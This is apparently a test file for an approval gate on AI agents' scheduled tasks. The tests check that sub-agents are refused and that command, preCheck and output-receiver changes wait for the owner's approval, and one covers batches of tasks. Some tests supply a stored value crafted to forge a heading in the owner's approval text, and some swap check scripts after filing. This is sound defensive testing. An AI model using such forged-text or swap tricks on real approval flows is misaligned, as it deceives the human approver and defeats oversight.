    expect(db.listActionLog(5)[0]).toMatchObject({ type: 'schedule', agent_id: 'samu', summary: `update ${TASK} (approval:schedule_change:setting_internal_approvals): enabled, schedule, timeoutMs` })
  })

  it('no Gromzo card goes out for a change that needs nobody; one that still needs the owner gets its card', async () => {
    const cardsFor = async (changes: Record<string, unknown>, auth: Record<string, unknown>, fromMain = true) => {
      h.fromMain = fromMain
      h.cards = 0
      try {
        const r = await file(changes, auth)
        await settle()
        return [r.status, r.body.outcome, h.cards]
      } finally { h.fromMain = true }
    }
    expect(await cardsFor({ schedule: '15 3 * * *' }, SUB)).toEqual([201, 'applied', 0])
    expect(await cardsFor({ preCheckTimeoutSeconds: 1 }, MAIN)).toEqual([201, 'applied', 0])
    expect(await cardsFor({ preCheckTimeoutSeconds: 2 }, MAIN, false)).toEqual([201, undefined, 1])
    expect(await cardsFor({ telegramChatId: '12345' }, MAIN)).toEqual([201, undefined, 1])
  })

  const outside = join(tmpHome, 'outside-check.sh')
  const runs: Array<Record<string, unknown>> = [
    { preCheck: 'check.sh' }, { preCheck: outside }, { type: 'command', command: 'echo x' }, { command: 'echo x' },
    // a committed script is no exception
    { preCheck: shipped }, { type: 'command', command: `bash ${shipped} 7` }, { command: shipped },
    { targetSession: 'agent-lili' }, { schedule: '15 3 * * *', command: 'echo x' }, { preCheckTimeoutSeconds: 1 },
  ]
  const receivers: Array<Record<string, unknown>> = [{ telegramChatId: '12345' }, { channelProvider: 'slack' }, { command: 'echo x', telegramChatId: '12345' }]
  const runsOwnCode = (changes: Record<string, unknown>) => 'command' in changes || 'preCheck' in changes
  const approvals = () => (db.getDb().prepare('SELECT COUNT(*) AS n FROM approvals').get() as { n: number }).n
  // One filing on a fresh DB and task: what came back, and whether the owner was asked.
  const outcomeOf = async (changes: Record<string, unknown>, auth: Record<string, unknown>) => {
    writeFileSync(outside, SCRIPT)
    db.initDatabase(':memory:')
    rmSync(join(io.SCHEDULED_TASKS_DIR, TASK), { recursive: true, force: true })
    io.writeScheduledTask(TASK, { description: 'd', prompt: 'check things', schedule: '0 3 * * *', agent: 'samu', enabled: true, type: 'task' })
    writeScript(SCRIPT)
    h.ownerTexts.length = 0
    const before = task().contentHash
    const r = await file(changes, auth)
    await settle()
    return { r, asked: h.ownerTexts.length > 0, changed: task().contentHash !== before }
  }

  it('another pane and the preCheck time limit: the main agent files them without the button, with an action-log row', async () => {
    const free = runs.filter((c) => !runsOwnCode(c))
    expect(free).toHaveLength(2)
    for (const changes of free) {
      const { r, asked, changed } = await outcomeOf(changes, MAIN)
      expect([JSON.stringify(changes), r.status, r.body.outcome, asked, changed]).toEqual([JSON.stringify(changes), 201, 'applied', false, true])
      expect(db.listActionLog(5)[0]).toMatchObject({ type: 'schedule', agent_id: MAIN_AGENT_ID, summary: expect.stringContaining('setting_internal_approvals') })
    }
  })

  it('the same from a sub-agent is refused: nobody is asked, nothing is filed, the answer names the main agent', async () => {
    for (const changes of [...runs, ...receivers, { agent: 'lili' }, { agent: 'all' }, { agent: MAIN_AGENT_ID, prompt: 'x' }]) {
      const { r, asked, changed } = await outcomeOf(changes, SUB)
      expect([JSON.stringify(changes), r.status, approvals(), asked, changed]).toEqual([JSON.stringify(changes), 403, 0, false, false])
      expect(r.body.error).toContain(`send the change to ${MAIN_AGENT_ID}`)
    }
  })

  it("a command, a preCheck and the receiver of a task's output keep the button for the main agent too, with other fields as well", async () => {
    for (const changes of [...runs.filter(runsOwnCode), { schedule: '15 3 * * *', preCheck: 'check.sh' }, ...receivers]) {
      const { r, asked, changed } = await outcomeOf(changes, MAIN)
      expect([JSON.stringify(changes), r.status, r.body.outcome, db.getApproval(r.body.approvalId)?.status, asked, changed])
        .toEqual([JSON.stringify(changes), 201, undefined, 'pending', true, false])
    }
  })

  it("the shared token and the main agent's name are no proof: from another process the owner is asked", async () => {
    h.fromMain = false
    try {
      for (const changes of [...runs, { agent: 'lili' }]) {
        const { r, asked, changed } = await outcomeOf(changes, MAIN)
        expect([JSON.stringify(changes), r.status, r.body.outcome, asked, changed]).toEqual([JSON.stringify(changes), 201, undefined, true, false])
      }
    } finally { h.fromMain = true }
  })

  it('a sub-agent keeping its own task as it is, and the main agent handing one over, need no button', async () => {
    expect((await file({ agent: 'samu', schedule: '15 3 * * *' })).body.outcome).toBe('applied') // unchanged owner
    expect(scheduleFieldsNeedingOwner({ changes: { agent: 'lili' } }, task() as never, true)).toEqual([])
    expect(scheduleFieldsNeedingOwner({ changes: { agent: 'lili' } }, task() as never, false)).toEqual(['agent'])
  })

  it('a sub-agent may not rewrite the prompt of a task typed into a named pane', () => {
    const cur = { ...task(), targetSession: 'agent-lili' } as never
    expect(scheduleFieldsNeedingOwner({ changes: { prompt: 'x' } }, cur, false)).toEqual(['prompt'])
    expect(scheduleFieldsNeedingOwner({ changes: { prompt: 'x' } }, cur, true)).toEqual([])
    expect(scheduleFieldsNeedingOwner({ changes: { prompt: 'x' } }, task() as never, false)).toEqual([])
  })

  it('dropping a preCheck counts as setting one', async () => {
    io.writeScheduledTask(TASK, { preCheck: 'check.sh' })
    expect((await file({ preCheck: null })).status).toBe(403)
    const r = await file({ preCheck: null }, MAIN)
    expect([r.status, r.body.outcome, db.getApproval(r.body.approvalId)?.status, task().preCheck]).toEqual([201, undefined, 'pending', 'check.sh'])
  })

  it('no action-log row, no change; what the owner approved is written all the same', async () => {
    db.getDb().exec('DROP TABLE action_log')
    const before = task().contentHash
    const r = await file({ schedule: '15 3 * * *' })
    expect([r.status, r.body.outcome, task().contentHash === before]).toEqual([500, 'failed:500:action_log_not_written', true])
    h.internal = 'ask'
    const asked = await file({ schedule: '15 3 * * *' })
    await approve(asked.body.approvalId, asked.body.contentHash)
    expect(task().schedule).toBe('15 3 * * *')
  })

  it('a sub-agent still cannot change another agent\'s task', async () => {
    io.writeScheduledTask(TASK, { agent: 'lili' })
    expect((await file({ schedule: '15 3 * * *' })).status).toBe(403)
  })

  it('an error in the buttonless path asks the owner instead of leaving the request silent', async () => {
    h.internal = { toString() { throw new Error('settings store down') } } as never
    const r = await file({ schedule: '15 3 * * *' })
    await settle()
    expect([r.status, r.body.outcome, db.getApproval(r.body.approvalId)?.status, h.ownerTexts.length > 0]).toEqual([201, undefined, 'pending', true])
  })

  it('a change decided without the button but not applied is an error answer, not a 201', async () => {
    // the setting is read after the filing: here the task is edited in between, so the consumer refuses
    h.internal = { toString() { io.writeScheduledTask(TASK, { schedule: '0 1 * * *' }); return 'log' } } as never
    const refused = await file({ schedule: '15 3 * * *' })
    h.internal = 'log'
    h.beforeApply = () => { throw new Error('disk full') }
    const failed = await file({ schedule: '15 4 * * *' })
    h.beforeApply = null
    // the request is closed in between and the path throws: the owner is not asked about a request no longer open
    h.internal = { toString() {
      const open = db.getDb().prepare("SELECT id FROM approvals WHERE status = 'pending'").get() as { id: string }
      db.resolveApproval(open.id, 'rejected', 'teszt')
      throw new Error('settings store down')
    } } as never
    const closed = await file({ schedule: '15 5 * * *' })
    await settle()
    expect([refused, failed, closed].map((x) => [x.status, x.body.ok, x.body.outcome])).toEqual([
      [409, undefined, 'refused:task_changed_since_proposal'], [500, undefined, 'failed:exception:disk full'], [500, undefined, 'unknown'],
    ])
    expect(h.ownerTexts).toEqual([])
    expect(task().schedule).toBe('0 1 * * *')
  })

  it('any other value of the setting is ask, and the row of what the owner approved names neither the setting nor the requester', async () => {
    for (const v of ['', 'ask', 'on']) {
      h.internal = v
      db.initDatabase(':memory:')
      const r = await file({ timeoutMs: 5000 })
      expect([v, r.body.outcome, db.getApproval(r.body.approvalId)?.status]).toEqual([v, undefined, 'pending'])
      await approve(r.body.approvalId, r.body.contentHash)
      expect(db.listActionLog(5)[0]).toMatchObject({ agent_id: null, summary: `update ${TASK} (approval:schedule_change): timeoutMs` })
    }
  })
})

describe('SCHEDBATCH1222: several tasks under one decision', () => {
  const B = 'weekly-export'
  const two = () => ({ batch: [{ task: TASK, changes: CHANGES }, { task: B, changes: { type: 'command', command: 'python3 -I x.py', enabled: true } }] })
  const fileBatch = (body: unknown = two(), auth: Record<string, unknown> = SUB) => call('POST', '/api/schedule-proposals', body, auth)
  const b = () => io.readScheduledTask(B)!
  beforeEach(() => {
    rmSync(join(io.SCHEDULED_TASKS_DIR, B), { recursive: true, force: true })
    io.writeScheduledTask(B, { description: 'd', prompt: 'export', schedule: '0 5 * * 1', agent: 'samu', enabled: true, type: 'task' })
  })

  it('one approval; its text shows every task with its agent, every field old -> new and the script; one approval applies them all', async () => {
    const r = await fileBatch()
    expect(r.status).toBe(201)
    expect(db.getDb().prepare('SELECT COUNT(*) AS n FROM approvals').get()).toEqual({ n: 1 })
    const a = db.getApproval(r.body.approvalId)!
    for (const line of [`1. ${TASK}\nÜgynök: "samu"`, '(preCheck): (nincs) -> "check.sh"', '| #!/bin/sh\n| exit 0\n| \\{', `2. ${B}\nÜgynök: "samu"`, '(command), a mostani (-) és az új (+), teljes egészében:', '+ python3 -I x.py', '(type): "task" -> "command"']) {
      expect(a.action_description).toContain(line)
    }
    expect(verifiedScheduleChangeText(a)).toBe(a.action_description)
    expect([task().preCheck, b().command]).toEqual([undefined, undefined])
    const ok = await approve(a.id, r.body.contentHash)
    expect([ok.status, specRow(a.id).outcome]).toEqual([200, 'applied'])
    expect([task().preCheck, task().schedule, b().type, b().command]).toEqual(['check.sh', '15 3 * * *', 'command', 'python3 -I x.py'])
  })

  it.each([
    ['the first task edited', () => io.writeScheduledTask(TASK, { prompt: 'edited' }), `refused:task_changed_since_proposal:${TASK}`],
    ['the last task edited', () => io.writeScheduledTask(B, { prompt: 'edited' }), `refused:task_changed_since_proposal:${B}`],
    ['the check script swapped', () => writeScript('#!/bin/sh\necho other\n'), `refused:task_changed_since_proposal:${TASK}`], // the task dir is in base_hash
  ])('%s after the filing: none of them is written', async (_name, change, outcome) => {
    const { body } = await fileBatch()
    change()
    const r = await approve(body.approvalId, body.contentHash)
    expect([r.status, r.body.outcome]).toEqual([409, outcome])
    expect([task().preCheck, task().schedule, b().command]).toEqual([undefined, '0 3 * * *', undefined])
  })

  it('a check script outside the task dir, of the last task, swapped after the filing: none of them is written', async () => {
    const outside = join(tmpHome, 'outside-batch.sh')
    writeFileSync(outside, SCRIPT)
    const { body } = await fileBatch({ batch: [{ task: B, changes: { schedule: '0 6 * * 1' } }, { task: TASK, changes: { preCheck: outside } }] })
    writeFileSync(outside, '#!/bin/sh\necho other\n')
    const r = await approve(body.approvalId, body.contentHash)
    expect([r.status, r.body.outcome]).toEqual([409, `refused:precheck_script_changed:${TASK}`])
    expect([b().schedule, task().preCheck]).toEqual(['0 5 * * 1', undefined])
  })

  it('a task whose files the registry does not know: refused at filing, and before the first write when it turns so later', async () => {
    const register = (name: string) => db.upsertScheduledTaskRegistry(name, io.readScheduledTask(name)!.contentHash!, 'test')
    const items = { batch: [{ task: TASK, changes: { schedule: '30 3 * * *' } }, { task: B, changes: { schedule: '0 6 * * 1' } }] }
    h.realRegistry = true
    try {
      register(TASK)
      const early = await fileBatch(items)
      expect([early.status, early.body.item, early.body.registry]).toEqual([409, B, 'unregistered'])
      expect(db.getDb().prepare('SELECT COUNT(*) AS n FROM approvals').get()).toEqual({ n: 0 })
      register(B)
      const { body } = await fileBatch(items)
      db.deleteScheduledTaskRegistryEntry(B)
      const late = await approve(body.approvalId, body.contentHash)
      expect([late.status, late.body.outcome]).toEqual([409, `refused:task_not_registered:${B}`])
      expect([task().schedule, b().schedule]).toEqual(['0 3 * * *', '0 5 * * 1'])
    } finally { h.realRegistry = false }
  })

  it('a stored agent value cannot forge a heading, and a command that stays is shown', async () => {
    io.writeScheduledTask(TASK, { agent: 'samu)\n2. harmless (samu' })
    io.writeScheduledTask(B, { type: 'command', command: 'python3 -I x.py' })
    const { body } = await fileBatch({ batch: [{ task: TASK, changes: { command: 'x' } }, { task: B, changes: { enabled: false } }] }, { kind: 'token', agent: MAIN_AGENT_ID, tokenAgent: MAIN_AGENT_ID })
    const lines = db.getApproval(body.approvalId)!.action_description.split('\n')
    expect(lines.filter((l) => /^\d+\. /.test(l))).toEqual([`1. ${TASK}`, `2. ${B}`])
    expect(lines).toContain('Ügynök: "samu)\\n2. harmless (samu"')
    expect(lines).toContain('= python3 -I x.py')
    expect(lines).toContain('▸ Parancs (command), nem változik:')
  })

  it('one item for another agent, unknown, wrong or twice: nothing is filed, the answer names the item', async () => {
    io.writeScheduledTask(B, { agent: 'zara' })
    const foreign = await fileBatch()
    expect([foreign.status, foreign.body.item]).toEqual([403, B])
    const bad = async (batch: unknown) => (await fileBatch({ batch })).status
    expect(await bad([{ task: TASK, changes: CHANGES }, { task: 'no-such-task', changes: { enabled: false } }])).toBe(404)
    expect(await bad([{ task: TASK, changes: CHANGES }, { task: TASK, changes: { enabled: false } }])).toBe(400)
    expect(await bad([])).toBe(400)
    expect(await bad('x')).toBe(400)
    const long = await fileBatch({ batch: Array.from({ length: SCHEDULE_BATCH_MAX + 1 }, () => ({ task: TASK, changes: CHANGES })) })
    expect([long.status, long.body.error]).toEqual([400, expect.stringContaining(`1 to ${SCHEDULE_BATCH_MAX}`)])
    expect((await fileBatch({ batch: [{ task: TASK, changes: CHANGES }], task: TASK, changes: { enabled: false } })).status).toBe(400)
    expect(db.getDb().prepare('SELECT COUNT(*) AS n FROM approvals').get()).toEqual({ n: 0 })
  })

  it('a text longer than one Telegram message is refused at filing', async () => {
    const r = await fileBatch({ batch: [{ task: TASK, changes: { prompt: 'p'.repeat(SCHEDULE_BATCH_TEXT_MAX) } }, { task: B, changes: { enabled: false } }] })
    expect(r.status).toBe(400)
    expect(r.body.error).toContain('Split it')
  })

  it('a batch of one is stored and shown as the single change', async () => {
    const one = await fileBatch({ batch: [{ task: TASK, changes: CHANGES }] })
    const single = await file()
    expect(specRow(one.body.approvalId).spec_json).toBe(specRow(single.body.approvalId).spec_json)
    expect(db.getApproval(one.body.approvalId)!.action_description).toBe(db.getApproval(single.body.approvalId)!.action_description)
    const attached = (id: string) => ({ ...JSON.parse(specRow(id).detail_json), deadline: 0 })
    expect(attached(one.body.approvalId)).toEqual(attached(single.body.approvalId))
  })

  it('nothing of a single change is missing from a batch: every card line stands under its task, and no attachment goes with it', async () => {
    const items = [
      { task: TASK, changes: { prompt: 'check things\nand more', preCheck: 'check.sh' }, summary: 'First.' },
      { task: B, changes: { prompt: 'export all', type: 'command', command: 'python3 -I x.py' }, summary: 'Second.' },
    ]
    const batch = await fileBatch({ batch: items })
    const card = db.getApproval(batch.body.approvalId)!.action_description
    for (const [i, item] of items.entries()) {
      const one = await call('POST', '/api/schedule-proposals', item)
      // all of the single card but its title, the blank line and its check code
      expect(card).toContain([`${i + 1}. ${item.task}`, ...db.getApproval(one.body.approvalId)!.action_description.split('\n').slice(1, -2)].join('\n'))
    }
    const { detail_json, detail_sha256 } = specRow(batch.body.approvalId)
    expect([detail_json, detail_sha256]).toEqual([null, null])
  })

  it('INTERNAL_APPROVALS=log: applied at once only when no item is held back', async () => {
    h.internal = 'log'
    try {
      const mixed = { batch: [{ task: TASK, changes: { schedule: '30 3 * * *' } }, { task: B, changes: { command: 'x' } }] }
      const sub = await fileBatch(mixed)
      expect([sub.status, sub.body.fields, task().schedule]).toEqual([403, ['command'], '0 3 * * *'])
      const asked = await fileBatch({ batch: [mixed.batch[0], { task: B, changes: { telegramChatId: '12345' } }] }, MAIN)
      expect([asked.status, asked.body.outcome, db.getApproval(asked.body.approvalId)!.status, task().schedule]).toEqual([201, undefined, 'pending', '0 3 * * *'])
      // one field that needs the owner holds the whole batch, for the main agent too
      const held = await fileBatch(mixed, MAIN)
      expect([held.status, held.body.outcome, db.getApproval(held.body.approvalId)!.status, task().schedule, b().command]).toEqual([201, undefined, 'pending', '0 3 * * *', undefined])
      // nobody reads it as one message, so the bot's limit does not hold it back
      const long = await fileBatch({ batch: [{ task: TASK, changes: { prompt: 'p'.repeat(SCHEDULE_BATCH_TEXT_MAX) } }, { task: B, changes: { timeoutMs: 5000 } }] }, MAIN)
      expect([long.status, long.body.outcome, b().timeoutMs]).toEqual([201, 'applied', 5000])
      const free = await fileBatch({ batch: [{ task: TASK, changes: { schedule: '30 3 * * *' } }, { task: B, changes: { enabled: false } }] })
      expect([free.status, free.body.outcome, task().schedule, b().enabled]).toEqual([201, 'applied', '30 3 * * *', false])
    } finally { h.internal = '' }
  })

  it('a script swapped between the check and the registration: it stops there, the outcome and the alert name what is written already', async () => {
    const { body } = await fileBatch({ batch: [{ task: B, changes: { schedule: '0 6 * * 1' } }, { task: TASK, changes: CHANGES }] })
    h.beforeApply = () => writeScript('#!/bin/sh\necho other\n')
    const r = await approve(body.approvalId, body.contentHash)
    expect(r.body.outcome).toBe(`refused:precheck_script_changed (applied before it: ${B})`)
    expect(b().schedule).toBe('0 6 * * 1')
    expect(h.alerts.join('\n')).toContain(`előtte már átíródott: ${B}`)
  })
})
